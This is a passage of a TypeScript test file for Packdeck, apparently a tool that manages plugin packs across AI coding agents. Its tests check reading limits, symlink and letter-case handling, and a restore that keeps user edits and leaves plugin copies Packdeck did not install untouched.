  assert.deepEqual(listed.filter((folder) => folder === "commands"), ["commands"]);
  assert.deepEqual(read.filter((file) => file === path.join("commands", "a.md")), [path.join("commands", "a.md")]);
});

// A folder inside one already walked, or the same folder or file under another letter case on a volume that ignores
// case, is one place: reading it again would repeat work, and a declaration read twice would count twice.
test("a folder named inside another, or by another letter case, is listed and read once", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  fs.mkdirSync(path.join(root, "commands", "git"), { recursive: true });
  fs.mkdirSync(path.join(root, "hooks"));
  fs.writeFileSync(path.join(root, "commands", "git", "b.md"), "---\ndescription: b\n---\nB\n");
  fs.writeFileSync(path.join(root, "hooks", "hooks.json"), JSON.stringify({ hooks: { Stop: [{ hooks: [{ type: "command", command: "echo done" }] }] } }));
  const caseless = fs.existsSync(path.join(root, "COMMANDS"));
  const manifest = { name: "copy", commands: ["./commands", "commands/git", ...(caseless ? ["Commands/GIT"] : [])], ...(caseless ? { hooks: "HOOKS/hooks.json" } : {}) };
  fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify(manifest));
  const listed: string[] = [];
  const read: string[] = [];
  const opendir = fs.opendirSync;
  const readFile = fs.readFileSync;
  t.mock.method(fs, "opendirSync", (folder: string, ...rest: []) => (listed.push(path.relative(root, folder).toLowerCase()), opendir(folder, ...rest)));
  t.mock.method(fs, "readFileSync", (file: string, ...rest: []) => (read.push(path.relative(root, String(file)).toLowerCase()), readFile(file, ...rest)));
  // The source answers a repeated listing from memory, so the walk itself is counted where it asks the source.
  const source = folderSource(root);
  const asked: string[] = [];
  const payload = readPayload({ ...source, list: (relative) => (asked.push(source.spell!(relative).toLowerCase()), source.list(relative)) });
  // Once to walk it: a place the manifest names inside a folder already walked is not asked about again.
  assert.equal(asked.filter((folder) => folder === "commands/git").length, 1, asked.join(", "));
  assert.deepEqual(listed.filter((folder) => folder === path.join("commands", "git")), [path.join("commands", "git")]);
  assert.deepEqual(read.filter((file) => file === path.join("commands", "git", "b.md")), [path.join("commands", "git", "b.md")]);
  assert.deepEqual(payload.declarations.map((item) => item.file), ["hooks/hooks.json"]);
  assert.deepEqual(payload.unreadable, []);
});

test("a copy's files count once against the reading limit, and a folder past it is named", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const folder = path.join(root, "parts", "aaaa", "data");
  fs.mkdirSync(folder, { recursive: true });
  // More than half the limit: listed and then read, each file would count twice.
  const half = Math.floor(SOURCE_LIMITS.files / 2) + 10;
  for (let index = 0; index < half; index++) fs.writeFileSync(path.join(folder, `${index}.txt`), "x");
  const within = readPayload(folderSource(root));
  assert.deepEqual(within.unreadable, []);
  assert.equal(within.files.size, half);
  for (let index = half; index <= SOURCE_LIMITS.files; index++) fs.writeFileSync(path.join(folder, `${index}.txt`), "x");
  assert.deepEqual(readPayload(folderSource(root)).unreadable, [{ what: "a folder Packdeck cannot read", file: "parts/aaaa/data" }]);
});

// A manifest naming more places than the reading limit, there or not, costs no more than the limit: a place past it is
// counted before the file system is asked about it, and the route is named once as holding more than Packdeck reads.
test("a copy's manifest naming more places than the reading limit asks the file system no more than the limit", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  const places = Array.from({ length: SOURCE_LIMITS.files + 100 }, (_item, index) => `commands/c${index}.md`);
  fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "copy", commands: places }));
  const asked = new Set<string>();
  const lstat = fs.lstatSync;
  // The distinct names are the observation, not a mock history of all the
  // route checks along the way to each missing file.
  fs.lstatSync = ((file: fs.PathLike, ...rest: []) => {
    if (/[\\/]c\d+\.md$/.test(String(file))) asked.add(path.basename(String(file)));
    return lstat(file, ...rest);
  }) as typeof fs.lstatSync;
  let payload: ReturnType<typeof readPayload>;
  try {
    payload = readPayload(folderSource(root));
  } finally {
    fs.lstatSync = lstat;
  }
  assert.ok(asked.size <= SOURCE_LIMITS.files, `${asked.size} places asked about`);
  assert.deepEqual(payload.unreadable.filter((item) => item.what.includes("more places")), [{ what: "the commands route names more places than Packdeck reads", file: ".claude-plugin/plugin.json" }]);
});

// A takeover is found by plugin name, and Packdeck's own setting for a generated plugin carries that plugin's name, so
// a pack whose plugin has a generated plugin's name must not lift the guard on that generated plugin's copy.
test("a pack whose plugin has a generated plugin's name leaves an Antigravity copy Packdeck did not install as it is", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  for (const dir of [homes.claude, homes.codex, homes.gemini]) fs.mkdirSync(dir, { recursive: true });
  const source = path.join(root, "source", "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const manifest = path.join(source, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "pd-work" }));
  const sent: string[] = [];
  const runner: CommandRunner = { run: (agent) => (sent.push(agent), success) };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
  const settings = path.join(homes.gemini, "config.json");
  const enabled = fs.readFileSync(settings, "utf8");
  const notice = `Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`;
  for (const step of [() => engine.off("Work"), () => engine.on("Work")]) {
    const { effects } = step();
    assert.ok(effects.includes(notice), effects.join("\n"));
    assert.equal(fs.readFileSync(settings, "utf8"), enabled, "Antigravity's own setting for the copy is unchanged");
  }
  assert.ok(!sent.includes("agy"));
  assert.ok(engine.restore().includes(notice));
  assert.equal(fs.readFileSync(settings, "utf8"), enabled, "restore leaves Antigravity's own setting for the copy");
  assert.equal(fs.readFileSync(path.join(copy, "mine.txt"), "utf8"), "put here by hand");
});

// Restore reads each settings file again just before writing or removing it, so an edit made in between, by a person or another
// program, is kept: that restore stops without touching the file, and a later one puts back Packdeck's changes around it.
test("restore keeps an edit made to a settings file while it runs", (t) => {
  const { homes } = withRunner(t, () => undefined);
  const settings = path.join(homes.claude, "settings.json");
  assert.ok(JSON.parse(fs.readFileSync(settings, "utf8")).enabledPlugins["pd-work@packdeck"], "Packdeck switched its plugin on");
  let armed = true;
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (!armed || path.resolve(file) !== path.resolve(settings)) return;
      armed = false;
      fs.writeFileSync(settings, JSON.stringify({ ...JSON.parse(fs.readFileSync(settings, "utf8")), theme: "dark" }));
    },
  });
  assert.throws(() => hooked.restore(), /settings\.json changed while Packdeck was reading it; settings\.json was not removed/);
  assert.equal(JSON.parse(fs.readFileSync(settings, "utf8")).theme, "dark");
  openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false }).restore();
  const restored = JSON.parse(fs.readFileSync(settings, "utf8"));
  assert.equal(restored.theme, "dark");
  assert.equal(restored.enabledPlugins?.["pd-work@packdeck"], undefined);
});

// What Packdeck installed is known by the Antigravity home's place, so the same home spelled another way, in another
// letter case on a volume that ignores it or through a link, finds the copy Packdeck installed and switches it.
test("an Antigravity home spelled another way finds the copy Packdeck installed", (t) => {
  const { homes } = withRunner(t, (homes, agent, args) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
  });
  const upper = path.join(path.dirname(homes.gemini), path.basename(homes.gemini).toUpperCase());
  const linked = path.join(path.dirname(homes.packdeck), "gemini-link");
  const respelled = fs.existsSync(upper) ? upper : (fs.symlinkSync(homes.gemini, linked, "junction"), linked);
  const other = openEngine({ home: homes.packdeck, homes: { ...homes, gemini: respelled }, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: false });
  const { effects } = other.off("Work");
  assert.ok(!effects.some((line) => line.startsWith("Antigravity's copy at ")), effects.join("\n"));
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(homes.gemini, "config.json"), "utf8")).plugins["pd-work"], { enabled: false });
});

// Antigravity's install as a stand-in: it replaces the copy whole with the plugin folder it is given.
const agyInstall = (homes: ReturnType<typeof defaultHomes>, agent: string, args: string[]) => {
  if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
  const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
  fs.rmSync(copy, { recursive: true, force: true });
  fs.cpSync(args[2], copy, { recursive: true });
};

// The agy command and Antigravity's setting are one guard: a copy with a name a generated plugin can have, which
// Packdeck did not install, is switched by neither, even when a profile takes over a plugin of that name.
test("agy is not told to switch an Antigravity copy whose setting Packdeck leaves as it is", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const source = path.join(root, "source", "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const manifest = path.join(source, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "pd-other" }));
  // An Antigravity plugin named pd-other, installed and switched off without Packdeck.
  const copy = path.join(homes.gemini, "plugins", "pd-other");
  fs.mkdirSync(copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
  const settings = path.join(homes.gemini, "config.json");
  fs.writeFileSync(settings, JSON.stringify({ plugins: { "pd-other": { enabled: false } } }));
  const switched: string[] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] !== "install") switched.push(args.join(" "));
      agyInstall(homes, agent, args);
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  assert.ok(effects.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-other"], { enabled: false });
  assert.deepEqual(switched.filter((line) => line.endsWith(" pd-other")), [], switched.join("\n"));
});

// One settings file has one record of what it was before Packdeck, however its home is spelled, so restore puts back
// exactly that after a switch through another spelling.
test("a switch through another spelling of the Antigravity home is restored to the settings before Packdeck", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  const settings = path.join(homes.gemini, "config.json");
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  fs.writeFileSync(settings, original);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const upper = path.join(path.dirname(homes.gemini), path.basename(homes.gemini).toUpperCase());
  const linked = path.join(root, "gemini-link");
  const respelled = fs.existsSync(upper) ? upper : (fs.symlinkSync(homes.gemini, linked, "junction"), linked);
  openEngine({ home: homes.packdeck, homes: { ...homes, gemini: respelled }, allowRoots: [root], registerWithCli: false }).off("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: false });
  engine.restore();
  assert.equal(fs.readFileSync(settings, "utf8"), original);
});

// The copy check before a settings write takes time, so the file is read again after it: an edit made during the check
// stops the write and is kept.
test("an edit made to Antigravity's settings while its copy is checked is kept", (t) => {
  const { homes } = withRunner(t, agyInstall);
  const settings = path.join(homes.gemini, "config.json");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  let armed = false;
  const lstat = fs.lstatSync;
  t.mock.method(fs, "lstatSync", (file: string, ...rest: []) => {
    if (armed && path.resolve(String(file)) === path.resolve(copy)) {
      armed = false;
      fs.writeFileSync(settings, JSON.stringify({ ...JSON.parse(fs.readFileSync(settings, "utf8")), theme: "dark" }));
    }
    return lstat(file, ...rest);
  });
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.resolve(file) === path.resolve(settings)) armed = true;
    },
  });
  assert.throws(() => hooked.off("Work"), /config\.json changed while Packdeck was reading it; config\.json was not written/);
  assert.equal(JSON.parse(fs.readFileSync(settings, "utf8")).theme, "dark");
});

// Restore removes a settings file Packdeck created only while it still holds what it held when Restore read it.
test("restore keeps an edit made to a settings file it is about to remove", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.codex, { recursive: true });
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const codex = path.join(homes.codex, "config.toml");
  assert.ok(fs.existsSync(codex), "Packdeck created Codex's settings");
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.resolve(file) === path.resolve(codex)) fs.writeFileSync(codex, 'model = "mine"\n');
    },
  });
  assert.throws(() => hooked.restore(), /config\.toml changed while Packdeck was reading it; config\.toml was not removed/);
  assert.equal(fs.readFileSync(codex, "utf8"), 'model = "mine"\n');
});

test("a restore retried after a settings edit preserves the existing Antigravity copy", (t) => {
  const sent: string[] = [];
  const { homes, engine, notes, plugin } = withRunner(t, (_homes, agent) => { sent.push(agent); });
  engine.allowPart(notes().id, notes().hash);
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.cpSync(plugin, copy, { recursive: true });
  const server = path.join(copy, "mcp_config.json");
  const before = fs.readFileSync(server);
  const claude = path.join(homes.claude, "settings.json");
  const runner: CommandRunner = { run: (agent) => (sent.push(agent), success) };
  let armed = true;
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: true,
    runner,
    beforeWrite: (file) => {
      if (!armed || path.resolve(file) !== path.resolve(claude)) return;
      armed = false;
      fs.writeFileSync(claude, JSON.stringify({ ...JSON.parse(fs.readFileSync(claude, "utf8")), theme: "dark" }));
    },
  });
  assert.throws(() => hooked.restore(), /settings\.json changed while Packdeck was reading it/);
  assert.deepEqual(fs.readFileSync(server), before);
  assert.ok(fs.existsSync(path.join(homes.gemini, "config.json")));
  const notices = openEngine({ home: homes.packdeck, homes, allowRoots: [path.dirname(homes.packdeck)], registerWithCli: true, runner }).restore();
  assert.ok(notices.some((line) => line.startsWith(`Antigravity's copy at ${copy} `)), notices.join("\n"));
  assert.deepEqual(fs.readFileSync(server), before);
  assert.ok(fs.existsSync(path.join(homes.gemini, "config.json")));
  assert.ok(!sent.includes("agy"));
});

// A name a manifest spells in another letter case and the file it names are one place against the reading limit.
test("a place a copy's manifest spells in another letter case counts once against the reading limit", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, "commands"), { recursive: true });
  if (!fs.existsSync(path.join(root, "COMMANDS"))) return t.skip("this volume tells letter case apart");
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  fs.writeFileSync(path.join(root, "commands", "deploy.md"), "---\ndescription: Deploy\n---\nDeploy the site.\n");
  const data = path.join(root, "parts", "aaaa", "data");
  fs.mkdirSync(data, { recursive: true });
  for (let index = 0; index < 40; index++) fs.writeFileSync(path.join(data, `${index}.txt`), "x");
  const manifest = (place: string) => fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "copy", commands: [place] }));
  const limit = SOURCE_LIMITS.files;
  t.after(() => (SOURCE_LIMITS.files = limit));
  // The smallest limit this copy fits within, its manifest naming the command as the disk spells it. The copy holds
  // 42 files in 5 folders: a limit of twice that, 94, is more than reading them all takes, so a copy that does not fit
  // even then is a reader that fails.
  manifest("commands/deploy.md");
  SOURCE_LIMITS.files = 1;
  while (readPayload(folderSource(root)).unreadable.length > 0 && SOURCE_LIMITS.files < 94) SOURCE_LIMITS.files += 1;
  assert.deepEqual(readPayload(folderSource(root)).unreadable, [], "the copy is read whole with its command spelled as on disk");
  manifest("COMMANDS/Deploy.md");
  assert.deepEqual(readPayload(folderSource(root)).unreadable, []);
});

// Restore and the audit go to the settings file and the copies Packdeck wrote to, not to wherever a home link points
// later.
test("a home link pointed elsewhere after a switch sends neither restore nor the audit to the other folder", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  const other = `${JSON.stringify({ theme: "other" }, null, 2)}\n`;
  for (const [folder, text] of [[first, original], [second, other]]) {
    fs.mkdirSync(folder, { recursive: true });
    fs.writeFileSync(path.join(folder, "config.json"), text);
  }
  const link = path.join(root, "gemini-link");
  fs.symlinkSync(first, link, "junction");
  const engine = openEngine({ home: homes.packdeck, homes: { ...homes, gemini: link }, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(first, "config.json"), "utf8")).plugins["pd-work"], { enabled: true });
  fs.unlinkSync(link);
  fs.symlinkSync(second, link, "junction");
  engine.restore();
  assert.equal(fs.readFileSync(path.join(second, "config.json"), "utf8"), other);
  assert.equal(fs.readFileSync(path.join(first, "config.json"), "utf8"), original);
  // A copy left in the first home holding a tool server Packdeck never wrote is still found by the next audit.
  const copy = path.join(fs.realpathSync.native(first), "plugins", "pd-work");
  fs.mkdirSync(copy, { recursive: true });
  fs.writeFileSync(path.join(copy, "mcp_config.json"), JSON.stringify({ mcpServers: { stray: { command: "node", args: ["stray.js"] } } }));
  const notices = engine.restore();
  assert.ok(notices.some((line) => line.includes(path.join(copy, "mcp_config.json"))), notices.join("\n"));
});

// A settings file whose folder is reached through a link that was not there when Packdeck wrote it is another file:
// restore writes nothing there and keeps what it needs to restore the file once it is back.
test("restore writes nothing to a settings file whose folder became a link after the switch, and keeps its record", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  fs.mkdirSync(homes.gemini, { recursive: true });
  const original = `${JSON.stringify({ theme: "light" }, null, 2)}\n`;
  fs.writeFileSync(path.join(homes.gemini, "config.json"), original);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const place = path.join(fs.realpathSync.native(homes.gemini), "config.json");
  const moved = path.join(root, "gemini-moved");
  const elsewhere = path.join(root, "elsewhere");
  const other = `${JSON.stringify({ theme: "other", plugins: { "pd-work": { enabled: true } } }, null, 2)}\n`;
  fs.renameSync(homes.gemini, moved);
  fs.mkdirSync(elsewhere);
  fs.writeFileSync(path.join(elsewhere, "config.json"), other);
  fs.symlinkSync(elsewhere, homes.gemini, "junction");
  const notices = engine.restore();
  assert.equal(fs.readFileSync(path.join(elsewhere, "config.json"), "utf8"), other);
  assert.ok(notices.includes(`${place} is no longer where Packdeck wrote it, so Packdeck restored nothing there; put it back and run restore again`), notices.join("\n"));
  fs.unlinkSync(homes.gemini);
  fs.renameSync(moved, homes.gemini);
  engine.restore();
  assert.equal(fs.readFileSync(path.join(homes.gemini, "config.json"), "utf8"), original);
});

// Undoing a settings write passes the same copy check the write passed, so a copy replaced by another before the
// rollback keeps its setting as Packdeck left it.
test("a rollback leaves the setting of an Antigravity copy replaced since the write as it is", (t) => {
  const { homes, engine, pack } = withRunner(t, agyInstall);
  // A saved Antigravity skill switch makes the rewrite write skills.json after config.json, the later write stopped here.
  engine.skillSwitch("review-pr", false, pack.id);
  const settings = path.join(homes.gemini, "config.json");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  fs.mkdirSync(path.dirname(copy), { recursive: true });
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: true });
  const hooked = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [path.dirname(homes.packdeck)],
    registerWithCli: false,
    beforeWrite: (file) => {
      if (path.resolve(file) !== path.resolve(path.join(homes.gemini, "skills.json"))) return;
      fs.rmSync(copy, { recursive: true, force: true });
      fs.mkdirSync(copy);
      fs.writeFileSync(path.join(copy, "mine.txt"), "put here by hand");
      throw new Error("stopped after the Antigravity settings write");
    },
  });
  assert.throws(() => hooked.off("Work"), (error: Error) => error.message.includes(`Antigravity's copy at ${copy} is not the one Packdeck installed`) && error.message.includes("could not be fully rolled back"));
  assert.deepEqual(JSON.parse(fs.readFileSync(settings, "utf8")).plugins["pd-work"], { enabled: false });
});

// A copy missing behind a link may be there for the agent: it is named as not checked, and Antigravity's setting for it
// is left as it is, rather than counted as no copy.
test("a copy missing behind a linked plugins folder is named as not checked rather than absent", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  for (const [home, target] of [[homes.gemini, "gemini-plugins"], [homes.codex, "codex-plugins"]]) {
    fs.mkdirSync(home, { recursive: true });
    fs.mkdirSync(path.join(root, target));
    fs.symlinkSync(path.join(root, target), path.join(home, "plugins"), "junction");
  }
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: false });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  assert.ok(effects.some((line) => line.startsWith(`Antigravity's copy at ${copy} could not be checked`)), effects.join("\n"));
  assert.equal(JSON.parse(fs.readFileSync(path.join(homes.gemini, "config.json"), "utf8")).plugins?.["pd-work"], undefined);
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck");
  assert.ok(effects.some((line) => line.startsWith("copies Packdeck cannot check, since a folder on the way to them is a link or cannot be read is still in ") && line.includes(cache)), effects.join("\n"));
});

// A place a copy's manifest names, missing behind a link inside the copy, is one Packdeck cannot read, not one that is
// not there.
test("a manifest place missing behind a link inside a copy is unreadable rather than absent", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const copy = path.join(root, "copy");
  fs.mkdirSync(path.join(copy, ".claude-plugin"), { recursive: true });
  fs.mkdirSync(path.join(root, "outside"));
  fs.symlinkSync(path.join(root, "outside"), path.join(copy, "linked"), "junction");
  fs.writeFileSync(path.join(copy, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "copy", commands: ["linked/deploy.md"] }));
  assert.notDeepEqual(readPayload(folderSource(copy)).unreadable, []);
});

// Restore replaces an Antigravity copy only while it is the very folder Packdeck's install left, and counts it cleaned
// only when what it then holds has no hook, tool server or part file.
test.skip("restore replaces only the Antigravity copy Packdeck installed and checks what it then holds", (t) => {
  let stale: Buffer | null = null;
  const { homes, engine, plugin, notes } = withRunner(t, (_homes, agent, args) => {
    if (agent !== "agy" || args[0] !== "plugin" || args[1] !== "install") return;
    const copy = path.join(_homes.gemini, "plugins", path.basename(args[2]));
    fs.rmSync(copy, { recursive: true, force: true });
    fs.cpSync(args[2], copy, { recursive: true });
    // An install that leaves a file of the earlier copy behind.
    if (stale) fs.writeFileSync(path.join(copy, "mcp_config.json"), stale);
  });
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const allow = () => {
    engine.on("Work");
    engine.allowPart(notes().id, notes().hash);
    assert.ok(fs.existsSync(path.join(copy, "mcp_config.json")));
  };
  allow();
  assert.deepEqual(engine.restore(), []);
  assert.ok(!fs.existsSync(path.join(copy, "mcp_config.json")));

  // The same bytes put back by hand are another folder, so restore leaves them and says so.
  allow();
  fs.rmSync(copy, { recursive: true });
  fs.cpSync(plugin, copy, { recursive: true });
  assert.ok(engine.restore().includes(`Antigravity's copy at ${copy} is not the one Packdeck installed, so Packdeck left it as it is; it may still run hooks or tool servers`));
  fs.rmSync(copy, { recursive: true });

  allow();
  stale = fs.readFileSync(path.join(copy, "mcp_config.json"));
  assert.ok(engine.restore().includes(`Antigravity did not replace its copy at ${copy}: it still holds mcp_config.json`));
});
// The approved dormant route preserves existing local references rather than reinstalling a copy over them.
test("restore preserves Antigravity copies with retained or changed server references", (t) => {
  for (const reference of ["github", "other", "moved"]) {
    const root = plainFolder("packdeck-reference-");
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const kit = path.join(root, "kit");
    fs.cpSync(toolkit, kit, { recursive: true });
    fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
    fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
    fs.mkdirSync(path.join(kit, "skills", "second"), { recursive: true });
    fs.writeFileSync(path.join(kit, "skills", "second", "SKILL.md"), "---\nname: second\ndescription: Another skill.\n---\n\nYou help.\n");
    const homes = defaultHomes(root);
    fs.mkdirSync(homes.gemini, { recursive: true });
    const sent: string[] = [];
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner: { run: (agent) => (sent.push(agent), success) } });
    const pack = engine.add(kit);
    engine.createProfile("Work");
    engine.addToProfile("Work", pack.id);
    engine.on("Work");
    const copy = path.join(homes.gemini, "plugins", "pd-work");
    fs.cpSync(path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work"), copy, { recursive: true });
    const file = path.join(copy, "skills", "releasing", "SKILL.md");
    if (reference === "other") fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace('"github"', '"other"'));
    const second = path.join(copy, "skills", "second", "SKILL.md");
    if (reference === "moved") {
      fs.writeFileSync(file, fs.readFileSync(file, "utf8").replace(/mcpServers: .*\n/, ""));
      fs.writeFileSync(second, '---\nname: second\ndescription: Another skill.\nmcpServers: ["github"]\n---\n\nYou help.\n');
    }
    const before = fs.readFileSync(file);
    const secondBefore = fs.readFileSync(second);
    assert.deepEqual(readPayload(folderSource(copy)).declarations.map((item) => item.name), [`tool server reference ${reference === "moved" ? "github" : reference}`]);
    const lines = engine.restore();
    assert.deepEqual(fs.readFileSync(file), before);
    assert.deepEqual(fs.readFileSync(second), secondBefore);
    assert.ok(lines.some((line) => line.includes(copy) && line.includes("left it as it is")), lines.join("\n"));
    if (reference !== "github") assert.ok(lines.some((line) => line.includes("tool server reference") && line.includes(reference === "moved" ? "second" : "other")), lines.join("\n"));
    assert.ok(!sent.includes("agy"));
  }
});

// Restore sends Antigravity to install only what Packdeck wrote and can read where agy installs from, and checks the copy
// is still the one Packdeck installed after that read, so a copy replaced during it is left as it is.
test.skip("restore sends Antigravity nothing when the plugin it would install is not the clean one, and leaves a copy replaced while that is read", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.mkdirSync(path.join(kit, "skills", "releasing"), { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "releasing", "SKILL.md"), releaseSkill);
  const homes = defaultHomes(root);
  const installs: string[] = [];
  let tamper = false;
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy" && args[0] === "plugin" && args[1] === "install") {
        installs.push(args[2]);
        const copy = path.join(homes.gemini, "plugins", path.basename(args[2]));
        fs.rmSync(copy, { recursive: true, force: true });
        fs.cpSync(args[2], copy, { recursive: true });
        const agentFile = path.join(copy, "skills", "releasing", "SKILL.md");
        if (tamper) fs.writeFileSync(agentFile, fs.readFileSync(agentFile, "utf8").replace('"github"', '"other"'));
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  tamper = true;
  engine.on("Work");
  tamper = false;
  const copy = path.join(homes.gemini, "plugins", "pd-work");
  const published = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");

  // Restore lets go of the plugin folder it held once it has finished changing it; the observer changes the plugin right
  // after that, before Antigravity's copy is replaced, as a failing disk or another program could.
  const close = fs.closeSync;
  const after = (change: (target: string) => void) => {
    let done = false;
    fs.closeSync = ((fd: number) => {
      const stat = fs.fstatSync(fd, { bigint: true });
      close(fd);
      const folder = fs.lstatSync(published, { bigint: true, throwIfNoEntry: false });
      if (!done && stat.isDirectory() && folder !== undefined && stat.dev === folder.dev && stat.ino === folder.ino) {
        done = true;
        change(published);
      }
    }) as typeof fs.closeSync;
  };
  try {
    for (const change of [
